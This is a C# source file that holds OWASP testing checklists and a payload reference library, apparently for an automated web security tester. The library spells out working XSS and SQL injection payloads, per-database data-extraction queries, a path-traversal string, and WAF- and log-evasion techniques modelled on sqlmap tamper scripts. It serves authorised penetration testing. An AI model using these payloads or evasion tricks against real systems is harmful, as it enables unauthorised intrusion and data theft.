namespace WreckItRalph.Setup.FileCreation;

/// <summary>
/// Comprehensive OWASP and security testing reference data.
/// </summary>
public static class OwaspReference
{
    /// <summary>
    /// OWASP Top 10 2021 categories with descriptions and test guidance.
    /// </summary>
    public static string GetOwaspTop10Reference() => @"
## OWASP Top 10 2021 - Comprehensive Reference

### A01:2021 - Broken Access Control
**Description:** Restrictions on authenticated users aren't properly enforced.
**CWEs:** CWE-22, CWE-23, CWE-35, CWE-59, CWE-200, CWE-201, CWE-219, CWE-264, CWE-275, CWE-276, CWE-284, CWE-285, CWE-352, CWE-359, CWE-377, CWE-402, CWE-425, CWE-441, CWE-497, CWE-538, CWE-540, CWE-548, CWE-552, CWE-566, CWE-601, CWE-639, CWE-651, CWE-668, CWE-706, CWE-862, CWE-863, CWE-913, CWE-922, CWE-1275

**Test Cases:**
- [ ] IDOR on user resources (change user ID in requests)
- [ ] Horizontal privilege escalation (access other users' data)
- [ ] Vertical privilege escalation (access admin functions as user)
- [ ] Forced browsing to authenticated pages
- [ ] Directory traversal (../../../etc/passwd)
- [ ] Missing function-level access control
- [ ] CORS misconfiguration allowing unauthorized origins
- [ ] JWT manipulation (algorithm confusion, signature bypass)
- [ ] Insecure direct object references in APIs
- [ ] Metadata manipulation (hidden fields, cookies, JWT claims)

---

### A02:2021 - Cryptographic Failures
**Description:** Failures related to cryptography leading to sensitive data exposure.
**CWEs:** CWE-261, CWE-296, CWE-310, CWE-319, CWE-321, CWE-322, CWE-323, CWE-324, CWE-325, CWE-326, CWE-327, CWE-328, CWE-329, CWE-330, CWE-331, CWE-335, CWE-336, CWE-337, CWE-338, CWE-339, CWE-340, CWE-347, CWE-523, CWE-720, CWE-757, CWE-759, CWE-760, CWE-780, CWE-818, CWE-916

**Test Cases:**
- [ ] Data transmitted in cleartext (HTTP instead of HTTPS)
- [ ] Weak TLS configuration (SSL Labs test)
- [ ] Sensitive data in URLs (tokens, credentials in query strings)
- [ ] Weak password hashing (MD5, SHA1 without salt)
- [ ] Hardcoded secrets in source/config files
- [ ] Predictable cryptographic keys
- [ ] Missing encryption for sensitive data at rest
- [ ] Weak random number generation
- [ ] Certificate validation bypass
- [ ] Exposed API keys, tokens in responses

---

### A03:2021 - Injection
**Description:** User-supplied data is not validated, filtered, or sanitized.
**CWEs:** CWE-20, CWE-74, CWE-75, CWE-77, CWE-78, CWE-79, CWE-80, CWE-83, CWE-87, CWE-88, CWE-89, CWE-90, CWE-91, CWE-93, CWE-94, CWE-95, CWE-96, CWE-97, CWE-98, CWE-99, CWE-100, CWE-113, CWE-116, CWE-138, CWE-184, CWE-470, CWE-471, CWE-564, CWE-610, CWE-643, CWE-644, CWE-652, CWE-917

**Test Cases:**
- [ ] SQL Injection (error-based, blind, time-based, union)
- [ ] NoSQL Injection (MongoDB operators: $ne, $gt, $regex)
- [ ] XSS Reflected (URL parameters, form inputs)
- [ ] XSS Stored (comments, profiles, messages)
- [ ] XSS DOM-based (document.location, innerHTML)
- [ ] Command Injection (; | && ` $())
- [ ] LDAP Injection
- [ ] XPath Injection
- [ ] Template Injection ({{7*7}}, ${7*7}, <%= 7*7 %>)
- [ ] Header Injection (CRLF, Host header)
- [ ] XML/XXE Injection
- [ ] Expression Language Injection

---

### A04:2021 - Insecure Design
**Description:** Missing or ineffective control design.
**CWEs:** CWE-73, CWE-183, CWE-209, CWE-213, CWE-235, CWE-256, CWE-257, CWE-266, CWE-269, CWE-280, CWE-311, CWE-312, CWE-313, CWE-316, CWE-419, CWE-430, CWE-434, CWE-444, CWE-451, CWE-472, CWE-501, CWE-522, CWE-525, CWE-539, CWE-579, CWE-598, CWE-602, CWE-642, CWE-646, CWE-650, CWE-653, CWE-656, CWE-657, CWE-799, CWE-807, CWE-840, CWE-841, CWE-927, CWE-1021, CWE-1173

**Test Cases:**
- [ ] Missing rate limiting on sensitive operations
- [ ] Business logic flaws (negative quantities, price manipulation)
- [ ] Race conditions (TOCTOU vulnerabilities)
- [ ] Missing anti-automation (CAPTCHA bypass)
- [ ] Unrestricted file upload (type, size, content)
- [ ] Insecure password recovery (predictable tokens)
- [ ] Missing re-authentication for sensitive actions
- [ ] Trust boundary violations
- [ ] Insufficient workflow validation
- [ ] Mass assignment vulnerabilities

---

### A05:2021 - Security Misconfiguration
**Description:** Missing security hardening, improper configurations.
**CWEs:** CWE-2, CWE-11, CWE-13, CWE-15, CWE-16, CWE-260, CWE-315, CWE-520, CWE-526, CWE-537, CWE-541, CWE-547, CWE-611, CWE-614, CWE-756, CWE-776, CWE-942, CWE-1004, CWE-1032, CWE-1174

**Test Cases:**
- [ ] Default credentials (admin/admin, test/test)
- [ ] Unnecessary features enabled (debug, trace)
- [ ] Verbose error messages exposing stack traces
- [ ] Directory listing enabled
- [ ] Missing security headers (CSP, X-Frame-Options, HSTS)
- [ ] Overly permissive CORS policy
- [ ] Unpatched systems (version disclosure)
- [ ] Cloud storage misconfiguration (public S3 buckets)
- [ ] Unnecessary HTTP methods enabled (TRACE, OPTIONS)
- [ ] XML external entity (XXE) processing enabled

---

### A06:2021 - Vulnerable and Outdated Components
**Description:** Using components with known vulnerabilities.
**CWEs:** CWE-1035, CWE-1104

**Test Cases:**
- [ ] Identify all client-side libraries and versions
- [ ] Identify server-side framework versions
- [ ] Check for known CVEs (npm audit, OWASP Dependency-Check)
- [ ] Outdated JavaScript libraries (jQuery, Angular, React)
- [ ] Unpatched CMS versions (WordPress, Drupal)
- [ ] End-of-life software components
- [ ] Vulnerable dependencies in package.json/requirements.txt

---

### A07:2021 - Identification and Authentication Failures
**Description:** Confirmation of user identity and session management weaknesses.
**CWEs:** CWE-255, CWE-259, CWE-287, CWE-288, CWE-290, CWE-294, CWE-295, CWE-297, CWE-300, CWE-302, CWE-304, CWE-306, CWE-307, CWE-346, CWE-384, CWE-521, CWE-613, CWE-620, CWE-640, CWE-798, CWE-940, CWE-1216

**Test Cases:**
- [ ] User enumeration (login, registration, password reset)
- [ ] Credential stuffing possible (no rate limiting)
- [ ] Brute force possible (no account lockout)
- [ ] Weak password policy (length, complexity)
- [ ] Password in URL or logs
- [ ] Session fixation
- [ ] Session doesn't expire or timeout
- [ ] Session not invalidated on logout
- [ ] Missing MFA on sensitive operations
- [ ] Insecure 'Remember Me' implementation
- [ ] Predictable session tokens

---

### A08:2021 - Software and Data Integrity Failures
**Description:** Code and infrastructure without integrity verification.
**CWEs:** CWE-345, CWE-353, CWE-426, CWE-494, CWE-502, CWE-565, CWE-784, CWE-829, CWE-830, CWE-915

**Test Cases:**
- [ ] Insecure deserialization (Java, PHP, .NET, Python pickle)
- [ ] Missing integrity checks on updates
- [ ] Unsigned/unverified CI/CD pipelines
- [ ] Dependency confusion attacks
- [ ] Object injection via user input
- [ ] Prototype pollution (JavaScript)
- [ ] Missing subresource integrity (SRI) for CDN resources

---

### A09:2021 - Security Logging and Monitoring Failures
**Description:** Insufficient logging, detection, monitoring, and response.
**CWEs:** CWE-117, CWE-223, CWE-532, CWE-778

**Test Cases:**
- [ ] Login failures not logged
- [ ] High-value transactions not logged
- [ ] Logs not protected from tampering
- [ ] Log injection possible
- [ ] No alerting for suspicious activities
- [ ] Sensitive data in logs (passwords, tokens)
- [ ] Missing audit trail for admin actions

---

### A10:2021 - Server-Side Request Forgery (SSRF)
**Description:** Fetching remote resources without validating user-supplied URLs.
**CWEs:** CWE-918

**Test Cases:**
- [ ] URL parameter accepts internal IPs (127.0.0.1, 10.x, 192.168.x)
- [ ] Bypass via DNS rebinding
- [ ] Bypass via URL encoding/obfuscation
- [ ] Access to cloud metadata (169.254.169.254)
- [ ] Port scanning via SSRF
- [ ] Protocol smuggling (file://, gopher://, dict://)
- [ ] Redirect-based SSRF bypass
";

    /// <summary>
    /// OWASP API Security Top 10 2023.
    /// </summary>
    public static string GetApiSecurityTop10() => @"
## OWASP API Security Top 10 2023

### API1:2023 - Broken Object Level Authorization (BOLA)
**Test Cases:**
- [ ] Change resource IDs in API calls to access other users' data
- [ ] Test sequential IDs (1, 2, 3...) for enumeration
- [ ] Test GUIDs/UUIDs for predictability
- [ ] Check if authorization is validated on each request

### API2:2023 - Broken Authentication
**Test Cases:**
- [ ] Test token expiration and refresh flows
- [ ] Brute force API keys and tokens
- [ ] Check JWT implementation (alg:none, weak secrets)
- [ ] Test OAuth flows for misconfigurations

### API3:2023 - Broken Object Property Level Authorization
**Test Cases:**
- [ ] Mass assignment (add extra fields in requests)
- [ ] Check if sensitive fields are returned (password hashes, internal IDs)
- [ ] Test GraphQL for over-fetching

### API4:2023 - Unrestricted Resource Consumption
**Test Cases:**
- [ ] Missing rate limiting
- [ ] Large payload attacks
- [ ] Pagination abuse (limit=999999)
- [ ] Regex DoS (ReDoS)

### API5:2023 - Broken Function Level Authorization
**Test Cases:**
- [ ] Access admin endpoints as regular user
- [ ] HTTP method tampering (GET vs POST vs PUT vs DELETE)
- [ ] Change role/privilege parameters

### API6:2023 - Unrestricted Access to Sensitive Business Flows
**Test Cases:**
- [ ] Bypass purchase flows
- [ ] Automated abuse of referral/bonus systems
- [ ] Scalping/hoarding attacks

### API7:2023 - Server Side Request Forgery (SSRF)
**Test Cases:**
- [ ] URL parameters accepting arbitrary URLs
- [ ] Webhook endpoints
- [ ] File import from URL features

### API8:2023 - Security Misconfiguration
**Test Cases:**
- [ ] CORS misconfiguration
- [ ] Missing TLS
- [ ] Verbose error messages
- [ ] Unnecessary HTTP methods

### API9:2023 - Improper Inventory Management
**Test Cases:**
- [ ] Find undocumented/hidden endpoints
- [ ] Test deprecated API versions
- [ ] Check for debug endpoints

### API10:2023 - Unsafe Consumption of APIs
**Test Cases:**
- [ ] Test how the API handles responses from third-party APIs
- [ ] Injection via third-party data
";

    /// <summary>
    /// OWASP Web Security Testing Guide (WSTG) v4.2 test case reference.
    /// </summary>
    public static string GetWstgReference() => @"
## OWASP WSTG v4.2 - Test Case Reference

### Information Gathering
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-INFO-01 | Search Engine Discovery | Find exposed info via Google dorks |
| WSTG-INFO-02 | Fingerprint Web Server | Identify server type and version |
| WSTG-INFO-03 | Review Webserver Metafiles | Check robots.txt, sitemap.xml |
| WSTG-INFO-04 | Enumerate Applications | Find all apps on the server |
| WSTG-INFO-05 | Review Webpage Content | Find comments, metadata, hidden fields |
| WSTG-INFO-06 | Identify Entry Points | Map all input vectors |
| WSTG-INFO-07 | Map Execution Paths | Understand application flow |
| WSTG-INFO-08 | Fingerprint Framework | Identify CMS/framework |
| WSTG-INFO-09 | Map Application Architecture | Understand tech stack |
| WSTG-INFO-10 | Identify Technologies | JavaScript libs, server techs |

### Configuration and Deployment
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-CONF-01 | Network Infrastructure | Test network config |
| WSTG-CONF-02 | Platform Configuration | Test server hardening |
| WSTG-CONF-03 | File Extension Handling | Test how extensions are processed |
| WSTG-CONF-04 | Backup Files | Find .bak, .old, ~ files |
| WSTG-CONF-05 | Admin Interfaces | Find admin panels |
| WSTG-CONF-06 | HTTP Methods | Test allowed methods |
| WSTG-CONF-07 | HTTP Strict Transport | Test HSTS |
| WSTG-CONF-08 | RIA Cross Domain Policy | Test crossdomain.xml |
| WSTG-CONF-09 | File Permissions | Test file access |
| WSTG-CONF-10 | Subdomain Takeover | Check abandoned subdomains |
| WSTG-CONF-11 | Cloud Storage | Test S3, Azure, GCP buckets |

### Identity Management
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-IDNT-01 | Role Definitions | Understand user roles |
| WSTG-IDNT-02 | User Registration | Test registration process |
| WSTG-IDNT-03 | Account Provisioning | Test account creation |
| WSTG-IDNT-04 | Account Enumeration | Find valid usernames |
| WSTG-IDNT-05 | Weak Username Policy | Test username requirements |

### Authentication
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-ATHN-01 | Encrypted Credentials | Test credential transport |
| WSTG-ATHN-02 | Default Credentials | Test default logins |
| WSTG-ATHN-03 | Weak Lockout | Test account lockout |
| WSTG-ATHN-04 | Authentication Bypass | Find auth bypass |
| WSTG-ATHN-05 | Remember Password | Test 'remember me' |
| WSTG-ATHN-06 | Browser Cache | Check cached credentials |
| WSTG-ATHN-07 | Weak Password Policy | Test password requirements |
| WSTG-ATHN-08 | Security Question | Test secret questions |
| WSTG-ATHN-09 | Password Reset | Test reset functionality |
| WSTG-ATHN-10 | OOB Authentication | Test 2FA/MFA |

### Authorization
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-ATHZ-01 | Directory Traversal | Test path traversal |
| WSTG-ATHZ-02 | Authorization Bypass | Bypass access controls |
| WSTG-ATHZ-03 | Privilege Escalation | Escalate privileges |
| WSTG-ATHZ-04 | IDOR | Insecure direct object refs |

### Session Management
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-SESS-01 | Session Schema | Analyze session tokens |
| WSTG-SESS-02 | Cookie Attributes | Check cookie flags |
| WSTG-SESS-03 | Session Fixation | Test fixation attacks |
| WSTG-SESS-04 | Exposed Variables | Find exposed session data |
| WSTG-SESS-05 | CSRF | Test CSRF protection |
| WSTG-SESS-06 | Logout Functionality | Test session termination |
| WSTG-SESS-07 | Session Timeout | Test idle timeout |
| WSTG-SESS-08 | Session Puzzling | Test session overloading |
| WSTG-SESS-09 | Session Hijacking | Test hijacking vectors |

### Input Validation
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-INPV-01 | Reflected XSS | Test reflected XSS |
| WSTG-INPV-02 | Stored XSS | Test persistent XSS |
| WSTG-INPV-03 | HTTP Verb Tampering | Test method override |
| WSTG-INPV-04 | HTTP Parameter Pollution | Test HPP |
| WSTG-INPV-05 | SQL Injection | Test SQLi |
| WSTG-INPV-06 | LDAP Injection | Test LDAP injection |
| WSTG-INPV-07 | XML Injection | Test XML injection |
| WSTG-INPV-08 | SSI Injection | Test server-side includes |
| WSTG-INPV-09 | XPath Injection | Test XPath injection |
| WSTG-INPV-10 | IMAP/SMTP Injection | Test mail injection |
| WSTG-INPV-11 | Code Injection | Test code execution |
| WSTG-INPV-12 | Command Injection | Test OS command injection |
| WSTG-INPV-13 | Format String | Test format strings |
| WSTG-INPV-14 | Incubated Vulnerability | Test second-order injection |
| WSTG-INPV-15 | HTTP Splitting | Test response splitting |
| WSTG-INPV-16 | HTTP Incoming Requests | Test request smuggling |
| WSTG-INPV-17 | Host Header Injection | Test host header attacks |
| WSTG-INPV-18 | SSTI | Test template injection |
| WSTG-INPV-19 | SSRF | Test server-side request forgery |

### Error Handling
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-ERRH-01 | Error Codes | Analyze error responses |
| WSTG-ERRH-02 | Stack Traces | Find stack trace leaks |

### Cryptography
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-CRYP-01 | TLS | Test TLS configuration |
| WSTG-CRYP-02 | Padding Oracle | Test padding oracle |
| WSTG-CRYP-03 | Sensitive Data | Test data encryption |
| WSTG-CRYP-04 | Weak Cryptography | Test crypto strength |

### Business Logic
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-BUSL-01 | Data Validation | Test business data validation |
| WSTG-BUSL-02 | Integrity Checks | Test request forgery |
| WSTG-BUSL-03 | Timing | Test timing attacks |
| WSTG-BUSL-04 | Function Limits | Test function abuse |
| WSTG-BUSL-05 | Usage Limits | Test usage quotas |
| WSTG-BUSL-06 | Workflow Bypass | Test workflow circumvention |
| WSTG-BUSL-07 | Defenses Against App Misuse | Test anti-automation |
| WSTG-BUSL-08 | Upload of Malicious Files | Test file upload |
| WSTG-BUSL-09 | Unexpected File Types | Test file type handling |

### Client-Side
| ID | Test Case | Description |
|----|-----------|-------------|
| WSTG-CLNT-01 | DOM-based XSS | Test DOM XSS |
| WSTG-CLNT-02 | JavaScript Execution | Test JS execution |
| WSTG-CLNT-03 | HTML Injection | Test HTML injection |
| WSTG-CLNT-04 | Client-Side URL Redirect | Test open redirects |
| WSTG-CLNT-05 | CSS Injection | Test CSS injection |
| WSTG-CLNT-06 | Client-Side Resource Manipulation | Test resource manipulation |
| WSTG-CLNT-07 | CORS | Test cross-origin policy |
| WSTG-CLNT-08 | Cross-Site Flashing | Test Flash security |
| WSTG-CLNT-09 | Clickjacking | Test UI redressing |
| WSTG-CLNT-10 | WebSockets | Test WebSocket security |
| WSTG-CLNT-11 | Web Messaging | Test postMessage |
| WSTG-CLNT-12 | Browser Storage | Test localStorage/sessionStorage |
| WSTG-CLNT-13 | SSTI (Client-side) | Test client template injection |
";

    /// <summary>
    /// Common payloads organized by vulnerability type.
    /// </summary>
    public static string GetPayloadReference() => @"
## Payload Reference Library

### XSS Payloads
**Basic:**
```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
""><script>alert(1)</script>
'><script>alert(1)</script>
```

**WAF Bypass:**
```
<ScRiPt>alert(1)</ScRiPt>
<img src=x onerror=""alert(1)"">
<svg/onload=alert(1)>
<script>alert`1`</script>
<img src=x onerror=alert&lpar;1&rpar;>
<svg><script>alert&#40;1&#41;</script>
%3Cscript%3Ealert(1)%3C/script%3E
```

**DOM XSS:**
```
javascript:alert(1)
data:text/html,<script>alert(1)</script>
#<script>alert(1)</script>
```

### SQL Injection Payloads
**Detection:**
```
'
''
`
)
')
'--
'/*
' OR '1'='1
' OR 1=1--
"""" OR """"=""""
```

**Union-based:**
```
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT 1,2,3--
' UNION SELECT username,password FROM users--
```

**Blind (Boolean):**
```
' AND 1=1--
' AND 1=2--
' AND SUBSTRING(username,1,1)='a'--
```

**Blind (Time-based):**
```
'; WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)--
' AND pg_sleep(5)--
```

### SQLMap-Style WAF Bypass Techniques (IMPORTANT)

**If basic payloads get blocked, apply these transformations in sequence:**

**1. Space Replacement (space2comment):**
```
SELECT * FROM users  →  SELECT/**/*//**/FROM/**/users
' OR 1=1--           →  '/**/OR/**/1=1--
```

**2. Case Variation:**
```
SELECT  →  SeLeCt, sElEcT, SELECT
UNION   →  UnIoN, uNiOn
```

**3. URL/Character Encoding (charencode):**
```
'        →  %27
<space>  →  %20, +, %09 (tab)
=        →  %3D
SELECT   →  %53%45%4C%45%43%54
```

**4. Double URL Encoding:**
```
'  →  %2527
/  →  %252F
```

**5. Comment Injection:**
```
UNION SELECT  →  UN/**/ION/**/SEL/**/ECT
UNION SELECT  →  /*!50000UNION*//*!50000SELECT*/
```

**6. Alternative Keywords:**
```
UNION ALL SELECT  →  UNION SELECT
OR 1=1            →  OR 2>1, OR 'a'='a'
AND 1=1           →  AND 2>1, && 1
```

**7. Null Byte Injection:**
```
payload%00.jpg
payload\x00
```

**Stacking Transformations (like sqlmap --tamper):**
Apply multiple techniques together:
```
Original:  ' OR 1=1--
Step 1:    '/**/OR/**/1=1--        (space2comment)
Step 2:    '/**/oR/**/1=1--        (case variation)
Step 3:    %27/**/oR/**/1%3D1--    (URL encode quotes/equals)
```

### DBMS Fingerprinting via Errors
Look for these signatures in error responses:

| Error Pattern | Database |
|--------------|----------|
| `ORA-` | Oracle |
| `PLS-` | Oracle PL/SQL |
| `mysql_`, `MySQL` | MySQL |
| `pg_`, `PostgreSQL` | PostgreSQL |
| `Microsoft SQL Server`, `MSSQL` | SQL Server |
| `SQLite` | SQLite |
| `DB2 SQL error` | IBM DB2 |
| `SQLSTATE` | Generic ODBC |

### Systematic Parameter Testing
**Test ALL parameters, not just obvious ones:**
- URL path segments: `/api/users/123` → test `123`
- Query params: `?id=1&sort=name` → test both
- POST body: all form fields
- JSON body: all keys and values
- Headers: Cookie, X-Forwarded-For, Referer, User-Agent
- Hidden fields: check source for hidden inputs

### SQLMap Complete Methodology (From Source Code)

**The following is extracted from sqlmap's actual XML payload definitions and Python source.**

#### SQLMap Injection Technique Types
```
stype 1: Boolean-based blind
stype 2: Error-based
stype 3: Inline queries
stype 4: Stacked queries
stype 5: Time-based blind
stype 6: UNION query
```

#### Boundary System (How to close existing SQL context)
SQLMap tries multiple ""boundaries"" to properly close the original query:
```
NUMERIC CONTEXT:
  Prefix: )       Suffix: AND [RANDNUM]=[RANDNUM]
  Prefix: ))      Suffix: AND (([RANDNUM]=[RANDNUM]
  Prefix: )))     Suffix: AND ((([RANDNUM]=[RANDNUM]

SINGLE-QUOTED STRING CONTEXT:
  Prefix: '       Suffix: AND 'a'='a
  Prefix: ')      Suffix: AND ('a'='a
  Prefix: ''))    Suffix: AND (('a'='a

DOUBLE-QUOTED STRING CONTEXT:
  Prefix: ""       Suffix: AND ""a""=""a
  Prefix: "")      Suffix: AND (""a""=""a

TEST PROGRESSION: Start with level 1 boundaries (simple), escalate to level 5 (complex)
```

#### Boolean-Based Blind Detection
```
TRUE condition:   AND [RANDNUM]=[RANDNUM]     → Should return SAME as original
FALSE condition:  AND [RANDNUM]=[RANDNUM1]    → Should return DIFFERENT

Example progression:
  1. id=1 AND 5234=5234    (TRUE - same as id=1)
  2. id=1 AND 5234=5235    (FALSE - different response)

If responses differ = BOOLEAN INJECTION CONFIRMED

Also test with OR (higher risk - may affect all rows):
  OR [RANDNUM]=[RANDNUM]
  OR NOT [RANDNUM]=[RANDNUM]
```

#### Time-Based Blind Detection (DB-Specific)
```
MYSQL >= 5.0.12:
  AND SLEEP([SLEEPTIME])
  AND (SELECT [RANDNUM] FROM (SELECT(SLEEP([SLEEPTIME])))[RANDSTR])
  Subquery version prevents multiple sleep calls in JOINs

MYSQL < 5.0.12:
  AND BENCHMARK([SLEEPTIME]000000,MD5('[RANDSTR]'))
  Note: BENCHMARK doesn't exist in older MySQL

POSTGRESQL:
  ;SELECT PG_SLEEP([SLEEPTIME])
  AND [RANDNUM]=(SELECT [RANDNUM] FROM PG_SLEEP([SLEEPTIME]))

MSSQL:
  ;WAITFOR DELAY '0:0:[SLEEPTIME]'
  AND [RANDNUM]=(SELECT [RANDNUM] FROM (SELECT(WAITFOR DELAY '0:0:[SLEEPTIME]'))a)

ORACLE:
  AND [RANDNUM]=DBMS_PIPE.RECEIVE_MESSAGE('[RANDSTR]',[SLEEPTIME])
  AND [RANDNUM]=(SELECT COUNT(*) FROM ALL_USERS T1,ALL_USERS T2,ALL_USERS T3,ALL_USERS T4,ALL_USERS T5)
  (heavy query method for older Oracle)

SQLITE:
  AND [RANDNUM]=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB([SLEEPTIME]00000000/2))))

Detection: Measure baseline, then if response time >= baseline + SLEEPTIME = CONFIRMED
```

#### Error-Based Detection (Data Extraction via Errors)
```
MYSQL >= 5.1 (EXTRACTVALUE):
  AND EXTRACTVALUE([RANDNUM],CONCAT('\','[DELIMITER]',([QUERY]),'[DELIMITER]'))
  Causes XPath error that includes query result in error message

MYSQL >= 5.5 (BIGINT overflow):
  AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT('[DELIMITER]',([QUERY]),'[DELIMITER]'))s), 8446744073709551610, 8446744073709551610)))

MYSQL >= 5.5 (EXP overflow):
  AND EXP(~(SELECT * FROM (SELECT CONCAT('[DELIMITER]',([QUERY]),'[DELIMITER]'))x))

MYSQL >= 5.6 (GTID_SUBSET):
  AND GTID_SUBSET(CONCAT('[DELIMITER]',([QUERY]),'[DELIMITER]'),[RANDNUM])

MYSQL >= 5.7.8 (JSON_KEYS):
  AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT('[DELIMITER]',([QUERY]),'[DELIMITER]')) USING utf8)))

POSTGRESQL:
  AND [RANDNUM]=CAST((SELECT (CASE WHEN ... THEN 1 ELSE 0 END))::text AS NUMERIC)

MSSQL:
  AND [RANDNUM]=CONVERT(INT,(SELECT ...))

Detection: Grep response for [DELIMITER]...result...[DELIMITER] pattern
```

#### UNION-Based Detection
```
Step 1: Determine column count
  UNION SELECT NULL--
  UNION SELECT NULL,NULL--
  UNION SELECT NULL,NULL,NULL--
  ... continue until no error (correct column count found)

Step 2: Find displayable columns
  UNION SELECT 'test1',NULL,NULL--
  UNION SELECT NULL,'test2',NULL--
  UNION SELECT NULL,NULL,'test3'--
  Look for which position appears in response

Step 3: Data extraction
  UNION SELECT NULL,username,password FROM users--

Character variations to try:
  - NULL
  - Random char/string
  - Random number

Test ranges: 1-10 columns, 11-20 columns, 21-30 columns...
```

#### Stacked Queries Detection
```
Most powerful - allows arbitrary commands:
  ;SELECT SLEEP([SLEEPTIME])--                    (MySQL)
  ;SELECT PG_SLEEP([SLEEPTIME])--                 (PostgreSQL)
  ;WAITFOR DELAY '0:0:[SLEEPTIME]'--              (MSSQL)
  ;SELECT DBMS_PIPE.RECEIVE_MESSAGE('[RANDSTR]',[SLEEPTIME]) FROM DUAL-- (Oracle)

Risk: Can execute INSERT, UPDATE, DELETE, DROP etc.
Detection: Same as time-based (response delay)
```

#### Complete Tamper Script Library
```python
# From sqlmap/tamper/ directory - use these when WAF blocks payloads:

SPACE BYPASS:
  space2comment.py     →  SELECT/**/id/**/FROM/**/users
  space2dash.py        →  SELECT--\nid--\nFROM--\nusers
  space2hash.py        →  SELECT#\nid#\nFROM#\nusers  (MySQL only)
  space2plus.py        →  SELECT+id+FROM+users
  space2mssqlblank.py  →  SELECT%00id%00FROM%00users
  space2mysqlblank.py  →  SELECT%A0id%A0FROM%A0users
  space2morecomment.py →  SELECT/**_**/id/**_**/FROM

CASE BYPASS:
  randomcase.py        →  SeLeCt Id FrOm UsErS
  uppercase.py         →  SELECT ID FROM USERS
  lowercase.py         →  select id from users

ENCODING:
  charencode.py        →  %53%45%4C%45%43%54 (URL encode)
  chardoubleencode.py  →  %2553%2545%254C (double URL encode)
  charunicodeencode.py →  %u0053%u0045%u004C (Unicode)
  base64encode.py      →  U0VMRUNUIEZ... (Base64)
  htmlencode.py        →  &#x53;&#x45;&#x4C; (HTML entities)

MYSQL-SPECIFIC:
  versionedkeywords.py     →  /*!UNION*//*!SELECT*/
  versionedmorekeywords.py →  /*!50000UNION*//*!50000SELECT*/
  halfversionedmorekeywords.py → /*!0UNION/*!0SELECT*/
  modsecurityversioned.py  →  /*!30000SELECT*/
  space2morehash.py        →  SELECT%23\n (# comments)

MSSQL-SPECIFIC:
  space2mssqlhash.py   →  SELECT%23%0Aid
  sp_password.py       →  Adds sp_password to hide from logs

QUOTE BYPASS:
  apostrophemask.py    →  ' becomes %EF%BC%87 (fullwidth)
  apostrophenullencode.py → ' becomes %00%27
  unmagicquotes.py     →  Bypasses PHP magic_quotes

LOGIC CHANGES:
  between.py           →  1=1 becomes 1 BETWEEN 0 AND 2
  equaltolike.py       →  = becomes LIKE
  greatest.py          →  > becomes GREATEST(...,...)
  least.py             →  < becomes LEAST(...,...)
  percentage.py        →  Adds % between chars: SE%LE%CT

FUNCTION BYPASS:
  concat2concatws.py   →  CONCAT becomes CONCAT_WS
  ifnull2ifisnull.py   →  IFNULL becomes IF(ISNULL())
  substring2leftright.py → SUBSTRING becomes LEFT/RIGHT

ADVANCED:
  randomcomments.py    →  S/**/E/**/L/**/E/**/C/**/T
  0eunion.py          →  UNION becomes 0eUNION (scientific notation)
  dunion.py           →  UNION becomes DUNION (for specific WAFs)
  misunion.py         →  UNION becomes -.1UNION (numeric context)
```

#### DBMS Fingerprinting (Error Signatures)
```
| Error Pattern                          | Database         |
|----------------------------------------|------------------|
| SQL syntax.*?MySQL                     | MySQL            |
| Warning.*?mysqli?_                     | MySQL (PHP)      |
| check the manual.*?MySQL server        | MySQL            |
| check the manual.*?MariaDB server      | MariaDB          |
| MySQLSyntaxErrorException              | MySQL (Java)     |
| com.mysql.jdbc                         | MySQL (Java)     |
| PostgreSQL.*?ERROR                     | PostgreSQL       |
| Warning.*?pg_                          | PostgreSQL (PHP) |
| org.postgresql                         | PostgreSQL (Java)|
| Driver.*?SQL.*?Server                  | MSSQL            |
| OLE DB.*?SQL Server                    | MSSQL            |
| System.Data.SqlClient                  | MSSQL (.NET)     |
| Unclosed quotation mark                | MSSQL            |
| \bORA-\d{5}                            | Oracle           |
| Oracle.*?Driver                        | Oracle           |
| quoted string not properly terminated  | Oracle           |
| SQL command not properly ended         | Oracle           |
| CLI Driver.*?DB2                       | IBM DB2          |
| SQLSTATE                               | Generic ODBC     |
| SQLite.*?Exception                     | SQLite           |
| Warning.*?sqlite_                      | SQLite (PHP)     |
| sqlite3.OperationalError               | SQLite (Python)  |
```

#### Risk Levels (From sqlmap)
```
Risk 1: Low - Safe payloads (AND-based)
Risk 2: Medium - May cause side effects (BENCHMARK, heavy queries)
Risk 3: High - Modifies data (OR-based, may return all rows)
```

#### Testing Levels (Request Budget)
```
Level 1: <100 requests   - Basic tests only
Level 2: 100-200 requests - Try harder
Level 3: 200-500 requests - Good coverage
Level 4: 500-1000 requests - Extensive
Level 5: >1000 requests  - Maximum thoroughness
```

### Skipfish-Style Differential Testing (CRITICAL)

**The key to reliable vulnerability detection is DIFFERENTIAL ANALYSIS:**
Don't just send a payload and look for errors - compare multiple responses!

**SQL Injection - Arithmetic Comparison Method:**
```
1. Send: id=9-8  (evaluates to 1 if interpreted as math)
2. Send: id=8-7  (also evaluates to 1)
3. Send: id=9-1  (evaluates to 8)

If response(9-8) == response(8-7) AND response(9-8) != response(9-1)
→ Server is evaluating arithmetic = SQL INJECTION CONFIRMED
```
This works because if the server just treats it as a string, all three would behave the same.

**For string parameters, use quote variations:**
```
1. Baseline: name=test
2. Test: name=test'  (single quote)
3. Test: name=test'' (escaped quote)

If response differs between test' and test'' → quote handling = SQLi likely
```

**Blind Injection - Timing Analysis:**
```
1. Measure BASELINE response time (e.g., 200ms)
2. Send payload with sleep: '; SLEEP(3)--
3. Expected time = baseline + 3000ms (with ~500ms tolerance)

If response time is 3000-3500ms → BLIND SQL INJECTION
